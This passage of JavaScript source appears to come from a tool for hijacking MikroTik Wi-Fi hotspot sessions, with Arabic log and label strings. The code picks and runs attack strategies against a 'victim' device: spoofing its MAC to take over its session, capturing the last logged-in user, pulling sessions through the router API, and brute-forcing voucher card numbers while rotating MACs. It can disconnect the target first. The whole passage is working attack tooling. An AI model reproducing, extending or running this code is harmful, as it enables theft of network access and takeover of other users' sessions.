        if (hijackProgress) hijackProgress.progress = 90;
        emitStep('verify_session', 'done', { sessionActive: true });
        return complete(true, { sessionActive: true }, null, 'session-found');
      }

      emitStep('detect_hotspot', 'done', detectedHotspot);
      if (hijackProgress) hijackProgress.progress = 65;

      emitStep('verify_session', 'running');
      emitLog(`🔍 تشغيل الاستراتيجية: ${STRATEGY_LABELS[strategy]?.label || strategy}`);

      let finalResult = { success: false, sessionInfo: null };

      if (strategy === 'session-wait') {
        const waitSec = config?.hijack?.sessionWaitMaxSec || 35;
        emitLog(`⏳ انتظار الجلسة لمدة ${waitSec} ثانية...`);
        const waitResult = await checkSessionViaStatus(detectedHotspot.url, waitSec, { victimMac: targetMac, victimIp: targetIp, ssid: currentSsid, gatewayIp: gatewayIp });
        finalResult = { success: waitResult.sessionActive, sessionInfo: waitResult };
      } else if (strategy === 'card-login') {
        emitLog(`💳 تجربة الكروت المتاحة...`);
        const cardResult = await tryCardLogin(detectedHotspot.url);
        finalResult = { success: cardResult.success, sessionInfo: cardResult.sessionInfo };
      } else if (strategy === 'api-session') {
        const apiResult = await tryApiSessionSteal(targetIp, targetMac);
        finalResult = { success: apiResult.success, sessionInfo: apiResult.sessionInfo };
      } else if (strategy === 'brute-force') {
        const bruteResult = await tryBruteForce(detectedHotspot.url);
        finalResult = { success: bruteResult.success, sessionInfo: bruteResult.sessionInfo };
      } else if (strategy === 'smart-auto') {
        const smartResult = await trySmartAuto(targetIp, targetMac, gatewayIp);
        finalResult = { success: smartResult.success, sessionInfo: smartResult.sessionInfo, strategy: smartResult.strategy };
      } else if (strategy === 'session-capture') {
        emitLog(`🎯 اقتناص الجلسة — جلب الـ lastuser...`);
        finalResult = await trySessionCapture(gatewayIp, currentSsid, targetMac, targetIp);
      }

      if (hijackProgress) hijackProgress.progress = 90;
      emitStep('verify_session', 'done', finalResult.sessionInfo);

      const effectiveStrategy = finalResult.strategy || strategy;

      if (!finalResult.success) {
        emitLog(`❌ ${STRATEGY_LABELS[effectiveStrategy]?.label || effectiveStrategy}: فشل`, 'error');
        return complete(false, finalResult.sessionInfo, null, effectiveStrategy);
      }

      return complete(true, finalResult.sessionInfo, null, effectiveStrategy);
    } catch (err) {
      return handleError(err);
    }
  },

  async quickHijack(targetIp, targetMac, options = {}) {
    return this.hijackTarget(targetIp, targetMac, { ...options, disconnectFirst: false });
  },

  async fullHijack(targetIp, targetMac, options = {}) {
    return this.hijackTarget(targetIp, targetMac, {
      ...options,
      disconnectFirst: true,
      disconnectDuration: 12,
    });
  },

  async verifyCurrentSession() {
    try {
      const result = await hotspotAuth.getRemainingQuota();
      if (result.isSuccess && result.value.isLoggedIn) {
        return {
          isSuccess: true,
          value: {
            isLoggedIn: true,
            sessionActive: true,
            quota: result.value,
            ourMac: await wifiManager.getCurrentMac(),
          },
          error: null,
          statusCode: 200,
        };
      }

      const check = await runPowerShell(CHECK_SCRIPT, []);
      return {
        isSuccess: true,
        value: {
          isLoggedIn: false,
          sessionActive: check.sessionActive || false,
          hotspotReachable: check.hotspotReachable || false,
          ourIp: check.ourIp,
          ourMac: check.ourMac,
        },
        error: null,
        statusCode: 200,
      };
    } catch (err) {
      return { isSuccess: false, value: null, error: err.message, statusCode: 500 };
    }
  },

  async analyzeTarget(targetIp, targetMac, gatewayIp) {
    const available = [];
    const cards = sessionStore.getCards().filter(c => c.status === 'ready' || c.status === 'active');

    const api = getMikrotikApi();
    if (api.enabled) {
      try {
        const activeSessions = await api.getActiveHotspotSessions();
        const targetSession = activeSessions.find(s => s.mac === (targetMac || '').toUpperCase());
        available.push({
          id: 'api-session',
          icon: '📡',
          label: 'API الراوتر',
          description: targetSession
            ? `✅ جلسة نشطة للهدف موجودة (${targetSession.user || 'مجهول'})`
            : `${activeSessions.length} جلسة نشطة (لكن ليست للهدف)`,
          confidence: targetSession ? 'very-high' : 'medium',
          priority: 0,
        });
      } catch (err) {
        available.push({
          id: 'api-session',
          icon: '📡',
          label: 'API الراوتر',
          description: `مهيأ لكن غير متاح: ${err.message}`,
          confidence: 'low',
          priority: 10,
        });
      }
    } else {
      available.push({
        id: 'api-session',
        icon: '📡',
        label: 'API الراوتر',
        description: 'غير مهيأ — هيئه في الإعدادات',
        confidence: 'low',
        priority: 10,
      });
    }

    if (gatewayIp || hotspotAuth.getConfig().url) {
      available.push({
        id: 'session-capture',
        icon: '🎯',
        label: 'اقتناص الجلسة',
        description: 'انتحال MAC وجلب lastuser مباشرة — أسرع استراتيجية',
        confidence: 'high',
        priority: 0,
      });
      available.push({
        id: 'session-wait',
        icon: '⏳',
        label: 'انتظار الجلسة',
        description: 'سرقة جلسة الضحية عبر MAC spoof + انتظار إعادة الاتصال',
        confidence: 'medium',
        priority: 1,
      });
    }

    available.push({
      id: 'brute-force',
      icon: '⚡',
      label: 'تخمين الكروت',
      description: 'تخمين أرقام الكروت مع تدوير MAC تلقائي',
      confidence: 'low',
      priority: 3,
    });

    if (cards.length >= 5) {
      available.push({
        id: 'card-login',
        icon: '💳',
        label: 'تسجيل الدخول بالكروت',
        description: `${cards.length} كرت متاح — ملاذ أخير`,
        confidence: 'low',
        priority: 8,
      });
    }

    available.sort((a, b) => a.priority - b.priority);

    const recommendation = available.find(a => a.confidence === 'very-high' || a.confidence === 'high')
      || available.find(a => a.confidence === 'medium')
      || available[0];

    // محاولة سابقة لتغيير MAC إلى هذا الهدف على الكرت المختار (known=false → غير معروف)
    const priorAttempt = adapterStore.getPriorAttempt(targetMac);
    const selectedAdapter = adapterStore.getSelected();

    return {
      targetIp, targetMac, gatewayIp,
      strategies: available,
      recommendation: recommendation ? recommendation.id : 'smart-auto',
      cardCount: cards.length,
      apiEnabled: api.enabled,
      adapter: (selectedAdapter && selectedAdapter.name) || '',
      adapterMac: (selectedAdapter && (selectedAdapter.permanentAddress || selectedAdapter.macAddress)) || '',
      priorAttempt,
    };
  },

  getState() {
    return {
      inProgress: hijackState.inProgress,
      lastResult: hijackState.lastResult,
      history: hijackState.history.slice(0, 20),
      historyCount: hijackState.history.length,
      strategies: this.getStrategies(),
    };
  },

  clearHistory() {
    hijackState.history = [];
    hijackState.lastResult = null;
    return { isSuccess: true, value: null, error: null, statusCode: 200 };
  },
};

module.exports = sessionHijack;
